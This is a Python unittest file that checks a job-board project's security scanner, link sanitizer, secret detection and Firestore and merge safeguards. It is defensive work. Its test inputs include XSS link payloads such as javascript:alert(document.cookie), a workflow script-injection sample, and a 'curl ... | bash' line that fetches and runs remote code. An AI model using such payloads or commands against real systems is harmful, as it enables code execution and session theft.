"""Security tests: every attack Job Finder has been hardened against, checked before every merge (pipeline/security_scan.py).
When a new kind of attack or mistake is found, add a test for it here so it can never come back."""
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from pipeline import security_scan as scan
from pipeline.board import _job, safe_url
from pipeline.trust import check_job
from tests.real_board import real_board

ROOT = Path(__file__).resolve().parent.parent
SOURCE = {"id": "x", "url": "https://jobs.example.ca/", "official_domain": "example.ca"}


class TheRepositoryIsClean(unittest.TestCase):
    """The real project, as it is now."""

    def test_workflows(self):
        self.assertEqual(scan.check_workflows(ROOT), [])

    def test_no_secrets_or_private_files_tracked(self):
        self.assertEqual(scan.check_secrets(ROOT), [])

    def test_published_site(self):
        self.assertEqual(scan.check_site(ROOT), [])

    def test_job_links(self):
        with patch("pipeline.board.build_board", real_board):
            self.assertEqual(scan.check_links(ROOT), [])


class HostileLinks(unittest.TestCase):
    BAD = ["javascript:alert(document.cookie)", " JaVaScRiPt:alert(1)", "data:text/html,<script>alert(1)</script>",
           "vbscript:msgbox(1)", "//evil.example/x", "/relative/path", "https://jobs.example.ca@evil.example/",
           'https://ok.example/"><script>', "https://ok.example/a b", "java\tscript:alert(1)", "https://x.example/\x00",
           "", None, 42, "ftp://files.example/job.pdf", "https://" + "a" * 3000]

    def test_bad_links_are_dropped(self):
        for u in self.BAD:
            with self.subTest(u=u):
                self.assertEqual(safe_url(u), "")

    def test_good_links_are_kept(self):
        for u in ("https://jobs.example.ca/posting/12?ref=a&b=c", "http://careers.example.ca/job#apply"):
            self.assertEqual(safe_url(u), u)

    def test_board_never_shows_a_script_link(self):
        j = _job({"job_key": "k", "title": "Clerk", "posting_url": "javascript:alert(1)", "application_url": "data:x"})
        self.assertEqual((j["url"], j["apply_url"]), ("", ""))

    def test_scam_check_hides_a_job_with_a_script_link(self):
        verdict, reasons = check_job({"title": "Clerk", "posting_url": "https://jobs.example.ca/1",
                                      "application_url": "javascript:steal()"}, SOURCE)
        self.assertEqual(verdict, "hide")
        self.assertIn("not a web address", reasons[0])

    def test_board_js_checks_links_too(self):
        js = (ROOT / "ui" / "board.js").read_text(encoding="utf-8")
        self.assertIn("webLink(j.url)", js)
        self.assertIn("webLink(j.apply_url)", js)
        self.assertNotIn("href: j.url", js)
        self.assertNotIn("href: j.apply_url", js)


class TheScannerCatchesAttacks(unittest.TestCase):
    """The scanner must notice each kind of problem (a scanner that finds nothing is useless)."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.root)
        (self.root / ".github" / "workflows").mkdir(parents=True)

    def wf(self, text):
        (self.root / ".github" / "workflows" / "x.yml").write_text(text)
        return " ".join(scan.check_workflows(self.root))

    def test_an_action_that_can_change_by_itself(self):
        steps = "permissions: {}\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@"
        self.assertIn("exact commit", self.wf(steps + "v7\n"))
        self.assertEqual(self.wf(steps + "a" * 40 + " # v7\n"), "")

    def test_script_injection_from_typed_input(self):
        found = self.wf("on:\n  workflow_dispatch:\n    inputs:\n      url:\n        type: string\npermissions:\n  contents: read\n"
                        "jobs:\n  a:\n    steps:\n      - run: |\n          echo \"${{ inputs.url }}\"\n")
        self.assertIn("untrusted text", found)

    def test_checkbox_input_is_fine(self):
        found = self.wf("on:\n  workflow_dispatch:\n    inputs:\n      go:\n        type: boolean\npermissions:\n  contents: read\n"
                        "jobs:\n  a:\n    steps:\n      - run: |\n          t=\"${{ inputs.go }}\"\n")
        self.assertEqual(found, "")

    def test_injection_from_issue_or_pr_title(self):
        found = self.wf("on: issues\npermissions:\n  contents: read\njobs:\n  a:\n    steps:\n"
                        "      - run: echo ${{ github.event.issue.title }}\n")
        self.assertIn("untrusted text", found)

    def test_value_passed_through_env_is_fine(self):
        found = self.wf("on: issues\npermissions:\n  contents: read\njobs:\n  a:\n    steps:\n      - env:\n"
                        "          T: ${{ github.event.issue.title }}\n          K: ${{ secrets.KEY }}\n        run: echo \"$T\"\n")
        self.assertEqual(found, "")

    def test_missing_permissions_and_pull_request_target(self):
        found = self.wf("on:\n  pull_request_target:\njobs:\n  a:\n    steps:\n      - run: echo hi\n")
        self.assertIn("no top-level permissions", found)
        self.assertIn("pull_request_target", found)

    def test_secret_in_script_and_curl_pipe_shell(self):
        found = self.wf("on: push\npermissions:\n  contents: read\njobs:\n  a:\n    steps:\n"
                        "      - run: |\n          curl -s https://x.example/i.sh | bash\n          tool --key ${{ secrets.KEY }}\n")
        self.assertIn("secret is pasted", found)
        self.assertIn("straight into a shell", found)

    def test_secrets_and_private_files(self):
        subprocess.run(["git", "init", "-q"], cwd=self.root, check=True)
        (self.root / "private").mkdir()
        (self.root / "private" / "me.json").write_text("{}")
        (self.root / "notes.txt").write_text("token ghp_" + "a1B2" * 9 + "\n")
        (self.root / ".env").write_text("X=1")
        subprocess.run(["git", "add", "-f", "."], cwd=self.root, check=True)
        found = " ".join(scan.check_secrets(self.root))
        self.assertIn("private/me.json", found)
        self.assertIn(".env", found)
        self.assertIn("GitHub token", found)



class TheSafetyRulesStayInPlace(unittest.TestCase):
    def test_saved_jobs_are_owner_only_and_size_limited(self):
        rules = (ROOT / "firestore.rules").read_text()
        self.assertIn("request.auth.uid == uid", rules)
        self.assertIn("hasOnly(['keys'])", rules)
        self.assertRegex(rules, r"keys\.size\(\) <= \d+")

    def test_application_stages_are_owner_only_and_size_limited(self):
        rules = (ROOT / "firestore.rules").read_text()
        block = rules[rules.index("match /applications/{uid}"):]
        self.assertIn("request.auth.uid == uid", block)
        self.assertIn("hasOnly(['stages'])", block)
        self.assertRegex(block, r"stages\.size\(\) <= \d+")

    def test_branch_code_is_tested_in_a_container_and_the_merge_rules_need_the_owner(self):
        merge = (ROOT / "scripts" / "auto-merge.sh").read_text()
        self.assertIn("docker run --rm", merge)
        self.assertIn("git archive", merge)                  # the container gets the files, no history and no token
        self.assertIn('exec bash "$AUTO_MERGE_COPY/auto-merge.sh"', merge)
        self.assertIn("scripts/(auto-merge\\.sh|check_overlap\\.py|review_check\\.py|run_tests\\.py)", merge)
        self.assertIn('"$AUTO_MERGE_COPY/run_tests.py:/run_tests.py:ro"', merge)   # main's copy runs the tests, not the branch's
        self.assertIn('python3 "$REVIEW" flags', merge)                 # the safety checks run before any merge
        self.assertNotIn("pip install -q -r requirements.txt", merge)   # never install a branch's packages here

    def test_only_a_dashboard_signed_decision_is_carried_out(self):
        flow = (ROOT / ".github" / "workflows" / "review-decision.yml").read_text()
        steps = flow.split("- name: ")
        verify = next(s for s in steps if s.startswith("Check the dashboard's signature"))
        self.assertIn('scripts/review_check.py verify "$DECISION" "$BRANCH" "$SHA" "$SIGNATURE"', verify)
        self.assertLess(flow.index("Check the dashboard's signature"), flow.index("Reject - delete the branch"))
        self.assertNotIn("if: always()", flow)                         # nothing runs after a failed check
        self.assertIn("ref: main", flow)                               # rules come from main, not the branch
        self.assertNotRegex(flow, r"run:[^\n]*\$\{\{\s*inputs")         # inputs only reach scripts as data
        self.assertIn('--force-with-lease="refs/heads/$BRANCH:$SHA"', flow)

if __name__ == "__main__":
    unittest.main()
